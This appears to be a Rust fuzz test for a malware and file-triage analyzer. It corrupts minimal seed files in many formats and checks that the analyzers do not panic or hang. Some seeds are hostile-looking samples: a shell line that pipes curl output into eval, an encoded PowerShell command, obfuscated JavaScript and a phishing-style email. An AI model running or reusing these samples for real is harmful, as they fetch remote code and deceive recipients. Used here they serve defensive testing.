use std::time::{Duration, Instant};

use viewpoint_analyzers::default_registry;
use viewpoint_core::{
    AnalyzerContext, ArtifactId, InvestigationMode, Limits, entropy::entropy_profile,
    hash::compute_hashes, identify::identify, strings::extract_strings,
};

struct Rng(u64);

impl Rng {
    fn next_u64(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }

    fn next_usize(&mut self, max: usize) -> usize {
        if max == 0 {
            0
        } else {
            (self.next_u64() as usize) % max
        }
    }

    fn next_u8(&mut self) -> u8 {
        (self.next_u64() & 0xFF) as u8
    }

    fn mutate(&mut self, src: &[u8]) -> Vec<u8> {
        let mut buf = src.to_vec();
        if buf.is_empty() {
            return buf;
        }
        let ops = 1 + self.next_usize(6);
        for _ in 0..ops {
            if buf.is_empty() {
                break;
            }
            match self.next_usize(6) {
                0 => {
                    // Single byte flip
                    let idx = self.next_usize(buf.len());
                    buf[idx] ^= 1 << self.next_usize(8);
                }
                1 => {
                    // Random byte overwrite
                    let idx = self.next_usize(buf.len());
                    buf[idx] = self.next_u8();
                }
                2 => {
                    // Inject 0xFF / 0x00 / length bomb bytes
                    let idx = self.next_usize(buf.len());
                    let val = if self.next_usize(2) == 0 { 0xFF } else { 0x00 };
                    let count = (1 + self.next_usize(8)).min(buf.len() - idx);
                    for b in &mut buf[idx..idx + count] {
                        *b = val;
                    }
                }
                3 => {
                    // Truncate
                    let new_len = self.next_usize(buf.len());
                    buf.truncate(new_len);
                }
                4 => {
                    // Duplicate a slice (bounded to 4 KiB)
                    if buf.len() < 4096 {
                        let start = self.next_usize(buf.len());
                        let len = (1 + self.next_usize(32)).min(buf.len() - start);
                        let chunk = buf[start..start + len].to_vec();
                        let pos = self.next_usize(buf.len());
                        buf.splice(pos..pos, chunk);
                    }
                }
                _ => {
                    // Random 1-4 bytes replaced with extreme integers
                    let idx = self.next_usize(buf.len());
                    let extreme: &[u8] = match self.next_usize(4) {
                        0 => &[0xFF, 0xFF, 0xFF, 0xFF],
                        1 => &[0x80, 0x00, 0x00, 0x00],
                        2 => &[0x7F, 0xFF, 0xFF, 0xFF],
                        _ => &[0x00, 0x00, 0x00, 0x01],
                    };
                    let take = extreme.len().min(buf.len() - idx);
                    buf[idx..idx + take].copy_from_slice(&extreme[..take]);
                }
            }
        }
        buf
    }
}

fn run_all_analyzers_timed(name: &str, data: &[u8], mode: InvestigationMode, check_limit: bool) {
    let ident = identify(data, name);
    let _ = entropy_profile(data);
    let _ = compute_hashes(data);
    let _ = extract_strings(data, 4, 200);

    let limits = Limits::for_mode(mode);
    let id = ArtifactId("A0001".to_string());
    let ctx = AnalyzerContext {
        id: &id,
        name,
        data,
        identification: &ident,
        depth: 0,
        decode_depth: 0,
        mode,
        limits: &limits,
    };
    let reg = default_registry();
    let start = Instant::now();
    for analyzer in reg.iter() {
        if analyzer.applies_to(&ctx) {
            let _ = analyzer.analyze(&ctx);
        }
    }
    let elapsed = start.elapsed();
    if check_limit {
        assert!(
            elapsed < Duration::from_secs(2),
            "Hang/slowdown on {name} (len={}, mode={mode}): {elapsed:?}",
            data.len()
        );
    }
}

fn warmup_analyzers() {
    // Trigger one-time LazyLock compilation (YARA-X rules and regex automata) before
    // enforcing the per-input latency bound.
    run_all_analyzers_timed(
        "warmup.sh",
        b"#!/bin/sh\necho warmup\n",
        InvestigationMode::Default,
        false,
    );
    run_all_analyzers_timed(
        "warmup.eml",
        b"From: a@example.org\r\nTo: b@example.org\r\nSubject: w\r\n\r\n<a href=\"https://example.org\">x</a>\r\n",
        InvestigationMode::Default,
        false,
    );
}

#[test]
fn fuzz_all_formats_truncated_and_corrupted() {
    let seeds: Vec<(&str, Vec<u8>)> = vec![
        (
            "a.png",
            b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x04tEXtk\x00v\x00\x00\x00\x00\x00\x00\x00\x00IEND\xaeB`\x82".to_vec(),
        ),
        (
            "a.jpg",
            b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00\xff\xfe\x00\x06test\xff\xda\x00\x08\x01\x01\x00\x00?\x00\xff\x00\xff\xd0\x12\xff\xd9tail".to_vec(),
        ),
        ("a.gif", b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xfe\x04hi!!\x00;\x01\x02\x03".to_vec()),
        ("a.bmp", b"BM\x46\x00\x00\x00\x00\x00\x00\x00\x36\x00\x00\x00\x28\x00\x00\x00\x02\x00\x00\x00\x02\x00\x00\x00\x01\x00\x18\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00ABCDEFGHIJKLMNOP".to_vec()),
        ("a.tif", b"II*\x00\x08\x00\x00\x00\x04\x00\x00\x01\x03\x00\x01\x00\x00\x00\x02\x00\x00\x00\x01\x01\x03\x00\x01\x00\x00\x00\x02\x00\x00\x00\x03\x01\x03\x00\x01\x00\x00\x00\x01\x00\x00\x00\x0e\x01\x02\x00\x05\x00\x00\x00\x3e\x00\x00\x00\x00\x00\x00\x00test\x00".to_vec()),
        ("a.webp", b"RIFF\x20\x00\x00\x00WEBPVP8 \x0c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00XMP \x04\x00\x00\x00abcd".to_vec()),
        ("a.ico", b"\x00\x00\x01\x00\x01\x00\x10\x10\x00\x00\x01\x00\x20\x00\x10\x00\x00\x00\x16\x00\x00\x00".to_vec()),
        ("a.psd", b"8BPS\x00\x01\x00\x00\x00\x00\x00\x00\x00\x03\x00\x00\x00\x10\x00\x00\x00\x10\x00\x08\x00\x03".to_vec()),
        ("a.zip", b"PK\x03\x04\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x00\x00\x04\x00\x00\x00\x05\x00\x00\x00a.txtdataPK\x01\x02\x14\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x00\x00\x04\x00\x00\x00\x05\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00a.txtPK\x05\x06\x00\x00\x00\x00\x01\x00\x01\x00\x33\x00\x00\x00\x27\x00\x00\x00\x00\x00".to_vec()),
        ("a.gz", b"\x1f\x8b\x08\x08\x01\x02\x03\x04\x00\x03name.txt\x00\x03\x00\x00\x00\x00\x00\x00\x00\x00\x00".to_vec()),
        ("a.tar", {
            let mut t = vec![0u8; 1024];
            t[..5].copy_from_slice(b"a.txt");
            t[124..128].copy_from_slice(b"0004");
            t[156] = b'0';
            t[257..263].copy_from_slice(b"ustar\x00");
            t
        }),
        ("a.bz2", b"BZh91AY&SY\x00\x00\x00\x00\x17rE8P\x90\x00\x00\x00\x00".to_vec()),
        ("a.xz", b"\xfd7zXZ\x00\x00\x04\xe6\xd6\xb4F\x02\x00!\x01\x16\x00\x00\x00t/\xe5\xa3\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00YZ".to_vec()),
        ("a.zst", b"\x28\xb5\x2f\xfd\x20\x04\x21\x00\x00abcd".to_vec()),
        ("a.7z", b"7z\xbc\xaf\x27\x1c\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00".to_vec()),
        ("a.cab", b"MSCF\x00\x00\x00\x00\x40\x00\x00\x00\x00\x00\x00\x00\x2c\x00\x00\x00\x00\x00\x00\x00\x03\x01\x01\x00\x01\x00\x00\x00\x00\x00\x00\x00".to_vec()),
        ("a.rar", b"Rar!\x1a\x07\x01\x00\x00\x00\x00\x00".to_vec()),
        ("a.elf", {
            let mut e = vec![0u8; 128];
            e[..4].copy_from_slice(b"\x7fELF");
            e[4] = 2; // 64-bit
            e[5] = 1; // LE
            e[40..48].copy_from_slice(&64u64.to_le_bytes());
            e[58..60].copy_from_slice(&64u16.to_le_bytes());
            e[60..62].copy_from_slice(&1u16.to_le_bytes());
            e
        }),
        ("a.exe", {
            let mut pe = vec![0u8; 256];
            pe[..2].copy_from_slice(b"MZ");
            pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
            pe[0x80..0x84].copy_from_slice(b"PE\x00\x00");
            pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
            pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
            pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
            pe
        }),
        ("a.macho", b"\xcf\xfa\xed\xfe\x07\x00\x00\x01\x03\x00\x00\x00\x02\x00\x00\x00\x01\x00\x00\x00\x48\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x19\x00\x00\x00\x48\x00\x00\x00__TEXT\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00".to_vec()),
        ("a.wasm", b"\x00asm\x01\x00\x00\x00\x01\x04\x01\x60\x00\x00\x02\x05\x01\x01a\x01b".to_vec()),
        ("a.class", b"\xca\xfe\xba\xbe\x00\x00\x00\x3d\x00\x0a".to_vec()),
        ("a.pdf", b"%PDF-1.7\n1 0 obj\n<< /OpenAction 2 0 R /Filter /FlateDecode >>\nstream\n\x78\x9c\x03\x00\x00\x00\x00\x01\nendstream\nendobj\n%%EOF".to_vec()),
        ("a.json", br#"{"secret":"abc","nested":{"arr":[1,2,3]}}"#.to_vec()),
        ("a.xml", br#"<?xml version="1.0"?><root attr="v"><item>hello</item></root>"#.to_vec()),
        ("a.html", br#"<!doctype html><html><head><title>t</title></head><body><script>eval('x')</script></body></html>"#.to_vec()),
        ("a.pcap", b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x0e\x00\x00\x00\x0e\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x08\x00".to_vec()),
        ("a.pcapng", b"\x0a\x0d\x0d\x0a\x1c\x00\x00\x00\x4d\x3c\x2b\x1a\x01\x00\x00\x00\xff\xff\xff\xff\xff\xff\xff\xff\x1c\x00\x00\x00".to_vec()),
        ("a.wav", b"RIFF\x24\x00\x00\x00WAVEfmt \x10\x00\x00\x00\x01\x00\x01\x00\x44\xac\x00\x00\x88\x58\x01\x00\x02\x00\x10\x00data\x00\x00\x00\x00".to_vec()),
        ("a.mp4", b"\x00\x00\x00\x18ftypisom\x00\x00\x02\x00isomiso2\x00\x00\x00\x08moov".to_vec()),
        ("a.flac", b"fLaC\x80\x00\x00\x22\x10\x00\x10\x00\x00\x00\x00\x00\x00\x00\x0a\xc4\x42\xf0\x00\x00\x00\x00".to_vec()),
        ("a.ogg", b"OggS\x00\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01\x07\x01vorbis".to_vec()),
        ("a.mp3", b"ID3\x03\x00\x00\x00\x00\x00\x10TIT2\x00\x00\x00\x05\x00\x00\x00Test".to_vec()),
        ("a.mkv", b"\x1a\x45\xdf\xa3\x9f\x42\x86\x81\x01\x42\xf7\x81\x01\x42\xf2\x81\x04\x42\xf3\x81\x08\x42\x82\x84webm".to_vec()),
        ("a.sqlite", b"SQLite format 3\x00\x10\x00\x01\x01\x00\x40\x20\x20\x00\x00\x00\x01\x00\x00\x00\x01".to_vec()),
        ("a.sh", b"#!/bin/sh\neval $(curl http://example.com)\n".to_vec()),
        ("a.ps1", b"powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgACcASABpACcA\n".to_vec()),
        ("a.js", b"const x = atob('aGVsbG8='); String.fromCharCode(65,66,67,68); 'ht'+'tp'+'://a';".to_vec()),
        ("a.eml", b"From: a@example.org\r\nReply-To: b@evil.invalid\r\nTo: c@example.org\r\nSubject: Hi\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"B\"\r\n\r\n--B\r\nContent-Type: text/html\r\n\r\n<a href=\"https://evil.invalid\">https://example.org</a>\r\n--B--\r\n".to_vec()),
        ("a.doc", {
            let mut o = vec![0u8; 1024];
            o[..8].copy_from_slice(&[0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
            o[0x1E..0x20].copy_from_slice(&9u16.to_le_bytes());
            o[0x20..0x22].copy_from_slice(&6u16.to_le_bytes());
            o[0x2C..0x30].copy_from_slice(&1u32.to_le_bytes());
            o[0x30..0x34].copy_from_slice(&1u32.to_le_bytes());
            o
        }),
        ("a.lnk", {
            let mut l = vec![0u8; 96];
            l[0..4].copy_from_slice(&0x4Cu32.to_le_bytes());
            l[4..20].copy_from_slice(&[0x01,0x14,0x02,0x00,0x00,0x00,0x00,0x00,0xC0,0x00,0x00,0x00,0x00,0x00,0x00,0x46]);
            l[20..24].copy_from_slice(&0x20u32.to_le_bytes());
            l[76..78].copy_from_slice(&4u16.to_le_bytes());
            l[78..82].copy_from_slice(b"test");
            l
        }),
        ("a.puzzle.txt", "<~87cURD]j7BEbo80~> 2m1b9h3d7X9z1k4m }1_tset{galf\u{200B}\u{200C}\u{200B}\u{200C}".as_bytes().to_vec()),
        ("a.b64", b"RkxBR3t0ZXN0X2Z1enp9".to_vec()),
        ("a.txt", b"-----BEGIN RSA PRIVATE KEY-----\nabc\n-----END RSA PRIVATE KEY-----\n".to_vec()),
        ("a.empty", vec![]),
        ("a.zero", vec![0u8; 256]),
        ("a.ff", vec![0xFFu8; 256]),
    ];

    warmup_analyzers();

    let mut rng = Rng(0xDEAD_BEEF_CAFE_BABEu64);
    for (name, seed) in &seeds {
        // Every prefix truncation
        for len in 0..=seed.len() {
            let prefix = &seed[..len];
            let res = std::panic::catch_unwind(|| {
                run_all_analyzers_timed(name, prefix, InvestigationMode::Default, true);
            });
            assert!(res.is_ok(), "PANIC on truncated prefix {name}[..{len}]");
        }
        // 150 mutated samples per format (Default) + 25 (Deep)
        for i in 0..150 {
            let mutated = rng.mutate(seed);
            let mode = if i >= 125 {
                InvestigationMode::Deep
            } else {
                InvestigationMode::Default
            };
            let res = std::panic::catch_unwind(|| {
                run_all_analyzers_timed(name, &mutated, mode, true);
            });
            assert!(
                res.is_ok(),
                "PANIC on mutated {name} iter={i} len={} mode={mode}",
                mutated.len()
            );
        }
    }
}
